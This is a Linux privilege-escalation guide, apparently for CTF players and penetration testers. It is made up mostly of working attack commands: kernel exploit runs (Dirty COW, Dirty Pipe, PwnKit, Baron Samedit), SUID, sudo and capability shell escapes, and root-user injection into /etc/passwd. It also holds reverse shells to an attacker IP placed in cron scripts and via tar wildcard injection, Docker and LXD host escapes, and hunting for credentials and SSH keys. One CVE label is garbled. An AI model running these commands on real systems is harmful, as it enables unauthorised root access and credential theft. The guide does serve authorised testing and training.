# Linux Privilege Escalation Guide

> A comprehensive guide to escalating privileges on Linux systems. When you land a low-privilege shell, this is your roadmap to root.

**Core principle:** Linux privilege escalation is about finding misconfigurations, not exploiting zero-days. The system administrator made a mistake somewhere — your job is to find it.

---

## Initial Enumeration

Always start with automated tools AND manual checks. Automated tools miss things, and manual checks help you understand the system.

```bash
# Automated enumeration (run both)
./linpeas.sh
linux-smart-enumeration.sh

# Manual — quick wins
whoami && id                    # Current user and groups
sudo -l                         # Sudo permissions (MOST IMPORTANT)
hostname                        # Hostname (may reveal role)
uname -a                        # Kernel version (kernel exploits)
cat /etc/os-release             # OS version
cat /etc/passwd                 # All users on the system
cat /etc/shadow 2>/dev/null     # Password hashes (if readable = instant root)
```

---

## 1. Kernel Exploits

**When to check:** When `uname -a` shows an older kernel version. Kernel exploits are risky (can crash the system) but effective.

```bash
# Check kernel version
uname -a
# Example: Linux target 4.4.0-116-generic #140-Ubuntu SMP x86_64 GNU/Linux

# Search for kernel exploits
searchsploit linux kernel 4.4.0
searchsploit linux kernel 4.4  privilege escalation

# Check specific kernel versions known to be vulnerable:
# 2.6.22 < 3.9  → "Dirty COW" (CVE-2016-5195)
# 4.4.0-116     → CVE-2017-16995
# 4.8.0-58      → CVE-2017-16695
# 4.14.0-4.14.2 → CVE-2017-5123
# < 5.8         → "Slippery Slope" (CVE-2021-4034, PwnKit)
# 5.8 - 5.16   → "Dirty Pipe" (CVE-2022-0847)
```

**Dirty COW (CVE-2016-5195) Example:**
```bash
# One of the most reliable kernel exploits
# Affects Linux kernel < 4.8.3 (most distributions)

# Compile the exploit
gcc -pthread dirty.c -o dirty -lcrypt

# Run — creates a user "firefart" with root UID
./dirty password123

# Switch to the new root user
su firefart
Password: password123
id
# uid=0(root) gid=0(root) groups=0(root)
```

**Dirty Pipe (CVE-2022-0847) Example:**
```bash
# Affects Linux kernel 5.8 - 5.16.11
# Allows overwriting files the user can read

# Overwrite /etc/passwd to add root user
./dirtypipe /etc/passwd

# Or overwrite SUID binary to get root shell
./dirtypipe /usr/bin/suid-binary
```

**PwnKit (CVE-2021-4034) Example:**
```bash
# Affects all Polkit versions since 2009
# Almost every major Linux distribution is vulnerable

# Compile and run
gcc cve-2021-4034.c -o pwnkit
./pwnkit
# Instant root shell
```

**⚠️ Warning:** Kernel exploits can panic the system. Always try other methods first. In a real engagement, kernel exploits should be a last resort.

---

## 2. SUID/SGID Binaries

**When to check:** ALWAYS. This is one of the most common privesc vectors on CTF machines.

```bash
# Find SUID binaries (run as owner, not as caller)
find / -perm -4000 -type f 2>/dev/null

# Find SGID binaries (run with group privileges)
find / -perm -2000 -type f 2>/dev/null

# Find both SUID and SGID
find / \( -perm -4000 -o -perm -2000 \) -type f 2>/dev/null

# Also check for world-writable SUID/SGID binaries
find / -perm -4000 -writable -type f 2>/dev/null
```

**GTFOBins — The definitive resource:** https://gtfobins.github.io/

### 2.1 Common SUID Exploitation

**find (SUID):**
```bash
# If find has SUID bit, it runs as root
find . -exec /bin/sh -p \;
# -p flag preserves the SUID privileges (doesn't drop them)
```

**vim (SUID):**
```bash
# Open vim as root
vim -c ':!/bin/sh'
# Or inside vim:
:shell
:set shell=/bin/shell:shell
```

**python (SUID):**
```bash
python -c 'import os; os.execl("/bin/bash", "bash", "-p")'
```

**bash (SUID):**
```bash
# -p flag is critical — it prevents bash from dropping privileges
bash -p
```

**cp (SUID):**
```bash
# Copy /etc/passwd after adding a root user
# Generate password hash:
openssl passwd -1 -salt hacker password123
# $1$hacker$z3jEZmYnGnO5xGz1kF5wR/

# Add to local copy of passwd:
echo 'hacker:$1$hacker$z3jEZmYnGnO5xGz1kF5wR/:0:0::/root:/bin/bash' >> /tmp/passwd

# Overwrite /etc/passwd
cp /tmp/passwd /etc/passwd

# Switch to hacker user
su hacker
Password: password123
```

**nmap (SUID — older versions):**
```bash
# Old nmap versions have interactive mode
nmap --interactive
nmap> !sh
# You now have a root shell
```

### 2.2 Custom SUID Binaries

If you find a custom SUID binary, analyze it:

```bash
# Check what it does
strings /path/to/suid-binary

# Run it and observe behavior
ltrace /path/to/suid-binary   # Library calls
strace /path/to/suid-binary   # System calls

# Check if it calls other programs without full path
# Example: system("cat /root/flag")
# → Create a malicious "cat" in PATH
echo '/bin/bash -p' > /tmp/cat
chmod +x /tmp/cat
export PATH=/tmp:$PATH
/path/to/suid-binary

# Check for shared library loading
ldd /path/to/suid-binary
# If it loads custom libraries from writable paths, replace them
```

---

## 3. Capabilities

**When to check:** When SUID checks come up empty. Capabilities are finer-grained permissions that can also lead to root.

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null
```

**Dangerous capabilities and their exploitation:**

| Capability | Exploitation |
|-----------|-------------|
| `cap_setuid` | Execute as any UID → `python -c 'import os; os.setuid(0); os.execl("/bin/bash","bash")'` |
| `cap_dac_read_search` | Bypass file read checks → read any file |
| `cap_dac_override` | Bypass file write checks → write to /etc/passwd |
| `cap_net_raw` | Can sniff network traffic, craft raw packets |
| `cap_net_admin` | Can modify network config, routing tables |

**cap_setuid Example:**
```bash
# If python3 has cap_setuid
getcap /usr/bin/python3.8
# /usr/bin/python3.8 = cap_setuid+ep

python3.8 -c 'import os; os.setuid(0); os.execl("/bin/bash", "bash")'
# Root shell!
```

**cap_dac_read_search Example:**
```bash
# If a binary can read any file
# Read /etc/shadow or SSH keys
./cap_binary /root/.ssh/id_rsa
```

---

## 4. Cron Jobs

**When to check:** When you see scheduled tasks running as root. Cron jobs that run scripts with weak permissions are a goldmine.

```bash
# Check system cron jobs
cat /etc/crontab
ls -la /etc/cron.*
cat /etc/cron.d/*

# Check user crontabs
crontab -l

# Check for world-writable cron scripts
find /etc/cron* -writable -type f 2>/dev/null

# Check for scripts called by cron that are writable
# Look at each script referenced in cron jobs:
ls -la /path/to/cron/script.sh
```

### 4.1 Writable Cron Script

```bash
# If a cron script is writable, add a reverse shell:
echo 'bash -i >& /dev/tcp/<attacker_ip>/4444 0>&1' >> /opt/cron-script.sh

# Or add an SUID bash:
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /opt/cron-script.sh

# Wait for cron to execute, then:
/tmp/rootbash -p
```

### 4.2 PATH Hijacking in Cron

```bash
# If a cron job runs a command without full path:
# Example: * * * * * root backup.sh  (calls "backup" without /usr/bin/)

# Check the PATH in /etc/crontab
cat /etc/crontab | grep PATH
# PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# If a writable directory is in PATH (or before the real binary):
echo '/bin/bash -p' > /usr/local/bin/backup
chmod +x /usr/local/bin/backup
# Cron runs your script instead of the real one
```

### 4.3 Wildcard Injection in Cron

```bash
# If a cron job uses tar with wildcard:
# Example: tar czf /tmp/backup.tar.gz *

# In the directory being archived:
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh shell.sh'

# shell.sh:
#!/bin/bash
bash -i >& /dev/tcp/<attacker_ip>/4444 0>&1

# When tar runs, it interprets --checkpoint and --checkpoint-action as arguments
```

---

## 5. World-Writable Files and Directories

```bash
# Find world-writable files (excluding /proc, /sys)
find / -writable -type f 2>/dev/null | grep -v '/proc\|/sys'

# Find world-writable directories
find / -writable -type d 2>/dev/null | grep -v '/proc\|/sys'

# Critical files to check for writability:
ls -la /etc/passwd        # If writable, add root user
ls -la /etc/shadow        # If writable, replace hash
ls -la /etc/sudoers       # If writable, add sudo privileges
ls -la /etc/hosts         # If writable, redirect traffic
ls -la /etc/crontab       # If writable, add cron job
```

**Writable /etc/passwd:**
```bash
# Generate password hash
openssl passwd -1 -salt hacker password123
# $1$hacker$z3jEZmYnGnO5xGz1kF5wR/

# Add root user
echo 'hacker:$1$hacker$z3jEZmYnGnO5xGz1kF5wR/:0:0::/root:/bin/bash' >> /etc/passwd

# Switch user
su hacker
Password: password123
```

---

## 6. Sudo Misconfigurations

**This is the #1 most common privesc vector in CTFs.**

```bash
# Check sudo permissions
sudo -l

# Common dangerous entries:
# (root) NOPASSWD: /usr/bin/vim
# (root) NOPASSWD: /usr/bin/find
# (root) NOPASSWD: /usr/bin/python
# (root) NOPASSWD: /usr/bin/perl
# (root) NOPASSWD: /usr/bin/nmap
# (root) NOPASSWD: /usr/bin/less
# (root) NOPASSWD: /usr/bin/more
# (root) NOPASSWD: /usr/bin/awk
# (root) NOPASSWD: /usr/bin/env
```

**Check GTFOBins for every binary you can run with sudo:** https://gtfobins.github.io/

### 6.1 Common Sudo Exploits

**vim:**
```bash
sudo vim -c ':!/bin/bash'
```

**find:**
```bash
sudo find / -exec /bin/bash \;
```

**python/perl/ruby:**
```bash
sudo python -c 'import os; os.execl("/bin/bash", "bash")'
sudo perl -e 'exec "/bin/bash";'
sudo ruby -e 'exec "/bin/bash"'
```

**less/more:**
```bash
sudo less /etc/shadow
# Inside less, type:
!/bin/bash
```

**awk:**
```bash
sudo awk 'BEGIN {system("/bin/bash")}'
```

**env:**
```bash
sudo env /bin/bash
```

### 6.2 Sudo Version Exploits

**CVE-2019-14287 (Sudo < 1.8.28):**
```bash
# If sudo -l shows: (ALL, !root) NOPASSWD: /usr/bin/vim
# You can't run as root... or can you?

sudo -u#-1 vim -c ':!/bin/bash'
# -1 wraps to 4294967295, which sudo treats as 0 (root)
```

**CVE-2021-3156 (Baron Samedit, Sudo < 1.9.5p1):**
```bash
# Heap overflow in sudo when processing command line arguments
# Check version:
sudo --version

# Exploit:
./exploit
# Instant root shell
```

---

## 7. NFS Misconfigurations

```bash
# Check NFS exports on the target
cat /etc/exports

# Look for "no_root_squash" — this means root on the client
# is mapped to root on the server (should be "root_squash")
# /share *(rw,no_root_squash)  ← VULNERABLE

# From attacker machine:
showmount -e <target>
mkdir /mnt/nfs
mount -t nfs <target>:/share /mnt/nfs

# Copy bash with SUID bit
cp /bin/bash /mnt/nfs/rootbash
chmod +s /mnt/nfs/rootbash

# Back on target:
./rootbash -p
# Root shell!
```

---

## 8. Docker Escape

```bash
# Check if user is in docker group
id
# uid=1000(user) gid=1000(user) groups=1000(user),998(docker)

# If in docker group, you can mount the host filesystem
docker run -v /:/host -it alpine chroot /host /bin/bash

# Or via docker socket
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host /bin/bash

# If docker API is exposed on a port
curl http://target:2375/containers/json
docker -H tcp://target:2375 run -v /:/host -it alpine chroot /host /bin/bash
```

---

## 9. LXC/LXD Escape

```bash
# Check if user is in lxd group
id
# groups=...lxd

# On attacker machine — build an Alpine image
git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
./build-alpine

# Transfer alpine-v3.13-x86_64-20210218_0139.tar.gz to target

# On target:
lxc image import ./alpine-v3.13-x86_64-20210218_0139.tar.gz --alias alpine
lxc image list

# Create and run container with host root mounted
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh

# Inside container, host filesystem is at /mnt/root
cd /mnt/root
# Full read/write access to host as root
```

---

## 10. Password Hunting

```bash
# Search for passwords in configuration files
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /opt/ 2>/dev/null
grep -r "password" /var/www/ 2>/dev/null
grep -r "password" /home/ 2>/dev/null

# Search for database connection strings
grep -r "DB_PASSWORD\|DATABASE_URL\|MYSQL_ROOT_PASSWORD" / 2>/dev/null

# Check bash history
cat ~/.bash_history
cat /home/*/.bash_history
cat /root/.bash_history 2>/dev/null

# Check for SSH keys
find / -name "id_rsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null
cat ~/.ssh/id_rsa

# Check for credentials in environment variables
env
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i pass

# Search common application config locations
find / -name "*.conf" -o -name "*.cfg" -o -name "*.ini" -o -name "*.env" 2>/dev/null
cat /var/www/html/wp-config.php       # WordPress
cat /var/www/html/config.php          # Generic
cat /opt/app/.env                     # Laravel / Node.js
cat /etc/mysql/my.cnf                 # MySQL
cat /etc/postgresql/*/main/pg_hba.conf  # PostgreSQL

# Crack found hashes
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
hashcat -m 1800 hashes.txt /usr/share/wordlists/rockyou.txt   # SHA-512 ($6$)
hashcat -m 500 hashes.txt /usr/share/wordlists/rockyou.txt    # MD5-crypt ($1$)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt   # NTLM
```

---

## 11. Scheduled Tasks (Systemd Timers)

```bash
# Check systemd timers
systemctl list-timers --all

# Check timer unit files
find /etc/systemd -name "*.timer" -exec cat {} \;
find /etc/systemd -name "*.service" -exec cat {} \;

# Look for custom services that run as root with writable scripts
```

---

## 12. Network Services (Local)

```bash
# Check for services listening on localhost only
ss -tlnp
netstat -tlnp

# These services might:
# 1. Not require authentication (designed for local access only)
# 2. Have weaker security than their externally-facing counterparts
# 3. Run with higher privileges

# Example: MySQL on 127.0.0.1:3306 → try root with no password
mysql -h 127.0.0.1 -u root -p

# Forward local port to attacker machine for analysis
# On attacker:
ssh -L 3306:127.0.0.1:3306 user@target
```

---

## Quick Reference: The Privesc Checklist

When you get a low-privilege shell, run these in order:

```bash
# 1. Quick wins
sudo -l
id
cat /etc/shadow 2>/dev/null

# 2. SUID/SGID
find / -perm -4000 -type f 2>/dev/null

# 3. Capabilities
getcap -r / 2>/dev/null

# 4. Cron jobs
cat /etc/crontab
ls -la /etc/cron.*

# 5. Writable files
find / -writable -type f 2>/dev/null | grep -v '/proc\|/sys'

# 6. Kernel version
uname -a

# 7. Password hunting
grep -r "password" /etc/ 2>/dev/null
cat ~/.bash_history

# 8. Groups (docker, lxd)
id

# 9. NFS
cat /etc/exports

# 10. Local services
ss -tlnp
```
